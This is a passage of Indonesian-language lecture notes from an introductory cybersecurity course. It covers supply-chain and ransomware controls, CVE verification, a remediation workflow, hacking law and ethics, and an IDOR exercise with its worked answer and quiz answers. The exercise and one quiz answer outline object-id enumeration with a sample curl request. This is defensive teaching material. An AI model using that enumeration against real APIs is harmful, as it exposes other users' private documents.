**2. Supply chain.** Dependency transitive, typo-squatting (`expres` vs `express`), `postinstall` script, maintainer account diambil alih, secret di CI, artifact yang bisa ditimpa. Serangan di sini efisien karena satu package bisa nyebar ke ribuan produk. Kontrol: lockfile, pin versi, `npm ci`, review dependency baru, SCA scan, secret scanning, minimalkan akses CI.

**3. Data breach.** Pola besarnya: kredensial (bukan exploit 0-day) → akses, lalu **API yang nggak dibatasi** dan **misconfiguration** (bucket public, DB kebuka). API adalah permukaan baru: authn ada, authz & rate limit nggak. Kontrol: MFA admin, rotasi kredensial, audit akses, object-level authz, rate limit, enkripsi data sensitif.

**4. Ransomware.** Model sekarang **extortion dua lapis**: exfil dulu, enkripsi, lalu ancam publikasi. Bayar nggak menjamin apa-apa. Kontrol: backup immutable + uji restore, MFA di RDP/VPN, segmentasi, EDR/deteksi enkripsi massal, tabel akses (siapa boleh ke mana), dan latihan IR.

**Catatan verifikasi** — ini yang paling praktis dari slide: dalam insiden PHP2Shell, ID CVE yang beredar sebelum rilis membawa **CVSS 10.0**, padahal skor resmi PHP **9.2**; tanggal rilis juga dimajukan gara-gara CVE bocor. Artinya: feeds otomatis, screenshot Twitter, dan artikel "URGENT CVSS 10" bisa salah. **Sumber primer** (vendor advisory, CVE record, CISA) tetap yang dipakai buat keputusan teknis. Sebaliknya, klaim "AI bisa autonomous hack semua sistem" juga butuh bukti — bedakan demo, laporan vendor, dan bukti independen.

---

## 12 / Practitioner Mindset — dari temuan ke tindakan

> **Alur kerja yang bisa dipakai pada hampir semua kasus.**
>
> **IDENTIFY → ASSESS → REMEDIATE → VERIFY**
>
> - Identify: aset & versi
> - Assess: risiko & eksposur
> - Remediate: patch / kontrol
> - Verify: uji & monitor
>
> *"Patch saja tidak cukup jika sistem sudah terkompromi: lakukan incident response."*

### Penjelasan

Ini versi operasional dari mindset di slide 01. Bedanya: di sini tiap langkah punya **pertanyaan yang harus dijawab dengan bukti**, bukan opini.

| Fase | Pertanyaan | Output konkret |
|---|---|---|
| **Identify** | Aset apa, versi apa, di mana, siapa yang punya, terpapar siapa? | inventory / SBOM / peta aset |
| **Assess** | Seberapa mungkin dipakai, sebesar apa dampaknya, kontrol apa yang sudah ada? | prioritas + alasan |
| **Remediate** | Patch / config / kode / mitigasi mana yang paling efektif & murah? | perubahan yang tercatat |
| **Verify** | Beneran hilang? Ketahuan kalau ada percobaan ulang? | test ulang + alert + bukti |

Yang paling sering dilewat: **Identify** (nggak tahu ada 3 server PHP lagi yang lupa diinventaris) dan **Verify** (patch dianggap selesai karena ticket ditutup). Tanpa verify, kamu nggak tahu apakah kontrolnya bekerja atau cuma "kelihatan bekerja".

### Contoh — satu advisory dependency, alur lengkap

Konteks: `npm audit` di repo Express menunjukkan advisory critical di `package-x`.

| Fase | Aksi | Bukti |
|---|---|---|
| Identify | `npm ls package-x` — ternyata cuma devDependency test, bukan runtime; versi 1.2.0 | output tree + `package-lock.json` |
| Assess | advisory butuh opsi `parseQuery: true` yang kita nggak pakai; tapi package ada di lockfile production build? cek Dockerfile | catatan reachability |
| Remediate | upgrade ke 1.2.3 (patch minor, tanpa breaking), update lockfile, PR | diff + CI hijau |
| Verify | test regresi, rebuild image, cek `npm ls` di container, tambah Dependabot alert | log build + alert tertutup |

Kalau ternyata advisory-nya soal **RCE yang sudah dieksploitasi** dan sistem kita udah kena, urutannya berubah: **isolasi → forensik → rotasi kredensial → rebuild** — patch masuk setelah itu, bukan sebagai langkah pertama.

---

## 13 / Ethics & Legality — skill tanpa etika = risiko baru

> **Selalu bekerja dalam batas otorisasi dan scope.**
>
> - **AUTHORIZED** — target sendiri / izin tertulis
> - **SCOPED** — target, waktu, metode, batasan
> - **RESPONSIBLE** — minimalkan akses data & dampak
>
> *"Gunakan lab legal. Jangan menguji website publik tanpa izin."*

### Penjelasan

Security skill itu **dual-use**: teknik yang sama bisa jadi audit atau tindak pidana, dan pembedanya bukan niat, tapi **izin**. Tiga hal yang harus jelas sebelum mulai:

1. **Otorisasi** — siapa yang berwenang memberi izin? Untuk kampus: unit IT, bukan "teman yang bilang boleh". Untuk program bug bounty: *scope* di halaman program. Untuk klien: kontrak + written authorization.
2. **Scope** — domain/IP mana, waktu kapan, metode apa yang boleh (scan? exploit? social engineering?), dan batasan data (jangan baca data user asli; kalau perlu, pakai akun tes).
3. **Responsible** — PoC minimal, jangan eksfiltrasi data asli, jangan ganggu availability, jangan akses data di luar yang perlu bukti, lapor lewat channel resmi, jangan publikasi sebelum fix.

Di Indonesia, akses ilegal diatur dalam **UU ITE (UU 11/2008, diubah UU 19/2016)**: Pasal 30 (akses tanpa hak), Pasal 31 (intersepsi), Pasal 32 (transfer/perubahan data tanpa hak), Pasal 33 (gangguan sistem), Pasal 34 (fasilitas ilegal), dengan ancaman di Pasal 46–50 — mis. Pasal 30 ayat (1) jo. Pasal 46 ayat (1): penjara maksimal **6 tahun** dan/atau denda **Rp600 juta**. Catatan: sebagian ketentuan ini diatur ulang oleh **UU 1/2023 (KUHP baru)** yang berlaku 2026, jadi untuk kasus nyata cek teks yang berlaku saat itu — bukan hafalan slide. *[detail pasal KUHP baru belum diverifikasi — cek JDIH]*

Yang paling sering bikin mahasiswa kena masalah: "cuma ngecek doang" ke website kampus/kantor tanpa izin, atau lanjut enumerasi setelah tahu ada bug. **Nemu bug tanpa izin ≠ boleh dieksploitasi.** Langkah benar: berhenti, catat seperlunya, lapor ke pemilik/security contact, atau lewat program disclosure.

### Contoh — batas aman

| Situasi | Boleh? | Yang benar |
|---|---|---|
| Scan `localhost:3000` proyek sendiri | ✅ | bebas, ini lab |
| DVWA/PortSwigger/HackTheBox/TryHackMe | ✅ | lab legal, environment dirancang buat itu |
| Website kampus, cari celah "buat belajar" | ❌ tanpa izin tertulis | minta izin unit IT / tanya apakah ada program disclosure |
| Program bug bounty HackerOne, domain di scope | ✅ | ikuti scope + rules, pakai akun tes, PoC minimal |
| Nemu IDOR di situs publik tanpa sengaja | ⚠️ | jangan lanjut enumerasi, laporkan, jangan simpan data orang |
| Bypass login aplikasi teman "buat nunjukin" | ❌ | itu akses tanpa hak, walau niatnya baik |

Prinsip praktis: **izin tertulis > asumsi; scope sempit > "sekalian aja"; laporan > pamer.**

---

## 14 / Mini Challenge — API bocorin dokumen user lain

> **Skenario:** API memungkinkan user membaca dokumen milik user lain.
>
> 1. **CIA?** prinsip mana yang terdampak?
> 2. **CLASSIFY** — threat, vulnerability, impact?
> 3. **FIX** — kontrol apa yang harus diterapkan?
> 4. **VERIFY** — bagaimana validasi perbaikannya?
>
> *Waktu: 10 menit · Fokus: reasoning, bukan eksploitasi.*

### Cara ngerjain (biar nggak ngarang)

Jawab berurutan, dan tiap jawaban harus bisa ditunjuk buktinya:

- **CIA** → tanya "apa yang berubah bagi pemilik data?" (kebocoran = C; bisa diubah = I; layanan mati = A).
- **Classify** → susun rantai asset → threat → vulnerability → exploit → impact. Jangan campur "vulnerability" sama "impact".
- **Fix** → satu kontrol utama + kontrol pendukung. Sebutkan di lapisan mana (kode, DB, monitoring).
- **Verify** → tes negatif (harus gagal), tes positif (harus tetap jalan), dan bukti monitoring.

<details>
<summary>Contoh jawaban (buka setelah nyoba sendiri)</summary>

**1. CIA.** Utama: **Confidentiality** — data pribadi pemilik lain kebaca tanpa izin. Kalau endpoint-nya juga bisa `PUT/DELETE` objek yang sama, tambah **Integrity**. Kalau enumerasi massal bikin DB/app berat, bisa nyerempet **Availability** (biasanya sekunder, jangan dipaksakan).

**2. Classify.**

| Istilah | Isi |
|---|---|
| Asset | dokumen pribadi (KTP, ijazah, surat) + metadata pemilik + kepercayaan user |
| Threat | user login yang iseng/kepo, akun hasil beli, insider, bot enumerasi |
| Vulnerability | **missing object-level authorization** (BOLA/IDOR) — handler cuma cek "sudah login", nggak cek `owner_id` |
| Exploit | ganti `id` di path/parameter; kalau id integer berurutan, tinggal loop |
| Attack | enumerasi 1..N, simpan respons |
| Impact | kebocoran data pribadi massal → kewajiban hukum (UU PDP), reputasi, potensi pemerasan |

**3. Fix.**

- **Utama (kode):** object-level check di setiap operasi — `WHERE id = $1 AND owner_id = $2`, deny by default, return `404` (bukan `403`) biar keberadaan objek nggak bocor. Terapkan juga ke list/detail/download/update/delete, bukan cuma satu endpoint.
- **Pendukung:** id non-sekuensial (UUID) — mitigasi enumerasi, **bukan** pengganti authz; rate limit + alert untuk pola enumerasi; audit log (siapa akses objek apa, hasil allow/deny); test otomatis di CI.
- **Struktural:** helper terpusat `getOwnedDoc(req.user, id)` supaya nggak ada handler yang lupa; review semua endpoint yang punya `:id`; prinsip least privilege di query DB.

**4. Verify.**

- **Tes negatif:** akun A minta dokumen B → harus `404`, body kosong, nggak ada data bocor (cek juga header & error message).
- **Tes positif:** akun A minta dokumen A → `200`, isi benar; admin (kalau ada) sesuai policy.
- **Tes enumerasi:** 100 id berurutan → semua `404` kecuali milik sendiri; rate limit/alert nyala.
- **Regresi:** test ini masuk CI, bukan cuma dicek manual sekali.
- **Monitoring:** alert "satu user akses >N objek berbeda/menit" + audit log lengkap; retest setelah deploy.

</details>

---

## 15 / Closing — lima hal yang wajib diingat

> **CIA** — tujuan keamanan · **CVE** — identitas kerentanan · **CVSS** — severity teknis · **PATCH** — mitigasi & verifikasi · **ETHICS** — izin dan tanggung jawab
>
> **NEXT:** Networking · Linux · HTTP · Web Security · Lab Practice

### Penjelasan

Lima ini semacam "kotak alat dasar" yang dipakai di semua pertemuan berikutnya:

1. **CIA** — bahasa buat menjelaskan *kenapa* sesuatu berbahaya, bukan cuma *apa*.
2. **CVE** — bahasa buat menunjuk kerentanan spesifik tanpa debat ("yang mana?").
3. **CVSS** — bahasa buat membandingkan severity, dengan sadar bahwa itu bukan risk.
4. **PATCH** — bahasa buat mitigasi, dan **verifikasi** setelahnya (bagian yang sering hilang).
5. **ETHICS** — bahasa buat batas: izin, scope, tanggung jawab.

Urutan next topic-nya masuk akal: tanpa **networking** (TCP/IP, DNS, port, TLS) kamu nggak bisa baca request; tanpa **Linux** kamu nggak bisa ngoprek server & log; tanpa **HTTP** kamu nggak paham request/response, header, cookie, status code — dan hampir semua bug web hidup di situ. Baru habis itu web security & lab.

---

## 16 / Resources — sumber belajar & verifikasi

> **Gunakan sumber primer untuk keputusan teknis.**
>
> | Sumber | URL |
> |---|---|
> | PHP Security | https://www.php.net/security/ |
> | NIST NVD | https://nvd.nist.gov/ |
> | CISA KEV | https://www.cisa.gov/known-exploited-vulnerabilities-catalog |
> | MITRE ATT&CK | https://attack.mitre.org/ |
> | OWASP Top 10 | https://owasp.org/www-project-top-ten/ |
> | NIST CSF | https://www.nist.gov/cyberframework |

### Tambahan yang kepakai di pertemuan ini

| Sumber | Buat apa |
|---|---|
| https://www.cve.org/ | record resmi CVE (part of CVE Program) |
| https://www.first.org/cvss/ | spec CVSS v4.0 + calculator |
| https://cwe.mitre.org/ | taksonomi CWE (kelas bug + contoh) |
| https://owasp.org/API-Security/ | OWASP API Top 10 — BOLA/IDOR ada di #1 |
| https://portswigger.net/web-security | lab web security gratis + materi per kelas bug |
| https://www.cisa.gov/news-events/alerts | alert resmi (contoh: alert PHP2Shell) |

### Tugas (dari slide)

> **Pilih 1 CVE/insiden 2025–2026, petakan CIA, dampak, sumber, dan mitigasi.**

Template jawaban biar konsisten:

```md
### CVE/insiden: <ID> — <nama>
- Produk & versi terdampak:
- Sumber primer (vendor advisory + NVD/KEV, tanggal akses):
- CIA yang terdampak + alasan:
- Impact (teknis & bisnis):
- Prasyarat eksploitasi (auth? config? user interaction?):
- Status eksploitasi (PoC / KEV / in-the-wild):
- Mitigasi + cara verifikasi:
- Kalau sistem kita sudah terkompromi, langkah IR-nya:
```

Kandidat yang gampang dicari datanya: **PHP2Shell** (`CVE-2026-109618`/`109619`, sudah dibahas di atas — bagus buat latihan "baca sumber primer"), atau insiden breach besar 2025–2026 dari laporan vendor (cari yang ada *root cause* teknisnya, bukan cuma "data 1 juta user bocor").

---

## Cek pemahaman

Jawab dulu, baru buka.

<details><summary>1. Apa beda authentication dan authorization? Beri satu contoh bug akibat ketuker.</summary>

Authn = siapa kamu (login/verifikasi identitas). Authz = kamu boleh apa (cek izin per aksi/objek). Bug klasik: endpoint cuma `verifyJwt` lalu `SELECT * FROM dokumen WHERE id = $1` — user login mana pun bisa baca dokumen orang lain (IDOR/BOLA). Authn-nya sukses, authz-nya nggak ada.
</details>

<details><summary>2. Kenapa CVSS 9.8 belum tentu jadi prioritas #1 buat kita?</summary>

CVSS mengukur severity teknis secara umum, bukan risk kita. Prioritas butuh eksposur (internet-facing? kode kepanggil?), bukti eksploitasi (PoC/KEV), dan dampak bisnis. CVE 9.8 di library yang nggak dieksekusi bisa lebih rendah prioritasnya daripada CVE 5.3 yang bypass login di endpoint publik.
</details>

<details><summary>3. Bedakan vulnerability, exploit, dan attack dalam satu skenario.</summary>

Vulnerability = kelemahannya (handler nggak cek `owner_id`). Exploit = teknik/kode yang memanfaatkannya (`curl /api/dokumen/1043` dengan token sendiri). Attack = kejadian nyata saat exploit dijalankan (loop id 1–500 dan menyimpan hasilnya).
</details>

<details><summary>4. Kenapa UUID bukan fix untuk IDOR?</summary>

UUID cuma bikin id susah ditebak — mengurangi enumerasi. Tapi kalau id-nya tetap bisa dipakai user lain (mis. dikirim lewat link/share), data tetap kebaca. Fix-nya tetap object-level authorization di server: cek kepemilikan di query/handler, deny by default.
</details>

<details><summary>5. Sebutkan dua prasyarat yang biasanya bikin CVE "nggak kena" ke kita.</summary>

Versi kita di luar range terdampak, dan kondisi prasyaratnya nggak terpenuhi (butuh login/admin, konfigurasi non-default, modul mati, platform beda). Makanya langkah 1–2 di workflow 60 detik itu product/version lalu prerequisites.
</details>

<details><summary>6. RCE ≠ root. Kenapa itu tetap bahaya?</summary>

Kode jalan sebagai user web server, tapi user itu biasanya bisa baca `.env`/config (kredensial DB & API), akses DB, pivot ke jaringan internal, dan bikin persistence. Di container sering jalan sebagai root. Jadi privilege terbatas cuma membatasi dampak, bukan menghilangkannya.
</details>

<details><summary>7. Kalau sistem sudah terkompromi, kenapa patch saja nggak cukup?</summary>

Patch menutup jalur masuk, tapi penyerang yang sudah di dalam tetap punya akses (webshell, akun, token). Yang dibutuhkan incident response: isolasi, forensik, rotasi kredensial, hapus persistence, rebuild dari image bersih, lalu verifikasi dan monitoring.
</details>

<details><summary>8. Apa yang harus ada sebelum kamu menguji sistem orang lain?</summary>

Otorisasi (izin dari yang berwenang), scope jelas (target, waktu, metode, batasan data), dan sikap responsible (PoC minimal, jangan eksfiltrasi data asli, lapor lewat channel resmi). Tanpa itu, ini bukan security testing — itu akses ilegal (UU ITE Pasal 30).
</details>

---

## Glosarium

| Istilah | Arti singkat |
|---|---|
| **Asset** | yang punya nilai & perlu dilindungi (data, sistem, reputasi) |
| **Threat** | aktor/niat yang bisa menimbulkan kerugian |
| **Vulnerability** | kelemahan konkret di sistem |
| **Exploit** | teknik/kode yang memanfaatkan vulnerability |
| **Attack** | kejadian nyata saat exploit dijalankan |
| **Risk** | kemungkinan × dampak |
| **CIA** | Confidentiality, Integrity, Availability |
| **Authn / Authz** | siapa kamu / boleh apa |
| **MFA** | multi-factor authentication (min. 2 faktor beda jenis) |
| **Passkey** | kredensial FIDO2 terikat domain, tahan phishing |
| **RBAC / ABAC** | otorisasi berbasis role / atribut |
| **Least Privilege** | akses minimum yang cukup |
| **Defense in Depth** | banyak lapisan kontrol |
| **Zero Trust** | verifikasi setiap request, bukan percaya jaringan |
| **Attack surface / vector** | titik yang terekspos / jalur serangan |
| **Hardening** | mengurangi & memperkuat permukaan |
| **CVE** | ID kerentanan publik |
| **CVSS** | skor severity teknis (0–10) |
| **CWE** | kategori jenis kelemahan |
| **NVD** | database NIST yang enrich CVE |
| **CISA KEV** | katalog CVE yang terbukti dieksploitasi |
| **EPSS** | probabilitas eksploitasi 30 hari |
| **SOC** | tim yang monitor & respons alert |
| **IR / DFIR** | incident response / digital forensics & IR |
| **BOLA / IDOR** | akses objek tanpa cek kepemilikan |
| **SQLi / XSS** | injeksi query / script di browser |
| **RCE** | remote code execution |
| **WAF** | web application firewall |
| **CSP** | content security policy (mitigasi XSS) |
| **SAPI** | server API PHP: FPM, mod_php, php-cgi, dll |
| **Use-after-free** | memori dipakai setelah dibebaskan (kelas bug memory safety) |

---

## Sumber & catatan verifikasi

**Dicek langsung (12 Des 2026):**
- `materi it learning 01.pptx.pdf` — materi utama, 16 slide (transkrip teks diekstrak dari PDF).
- PHP security release & advisory, 21 Okt 2026 — https://www.php.net/security/
- CISA alert "Critical Vulnerabilities in PHP Require Immediate Patching" (21 Okt 2026, rev. 26 Okt 2026) — https://www.cisa.gov/news-events/alerts/2026/10/21/critical-vulnerabilities-php-require-immediate-patching
- Tenable FAQ PHP2Shell (versi terdampak, fix, timeline, KEV) — https://www.tenable.com/blog/php2shell-cve-2026-109618-cve-2026-109619-frequently-asked-questions-about-critical-php-remote
- CVE record `CVE-2026-109618` (CWE, assigner) — https://www.cve.org/CVERecord?id=CVE-2026-109618
- UU ITE Pasal 30 jo. 46 (akses ilegal, ancaman pidana) — teks di JDIH Komdigi

**Belum diverifikasi / perlu dicek sendiri:**
- Detail pasal di UU 1/2023 (KUHP baru) yang menggantikan sebagian ketentuan UU ITE — cek JDIH sebelum dipakai di tulisan formal.
- Angka EPSS & skor CVSS per-CVE berubah tiap hari; ambil dari first.org / NVD saat dipakai, bukan dari catatan ini.

> Catatan: semua contoh serangan di sini ditulis untuk **lab sendiri** atau target dengan izin. Jangan dijalankan ke sistem orang lain.
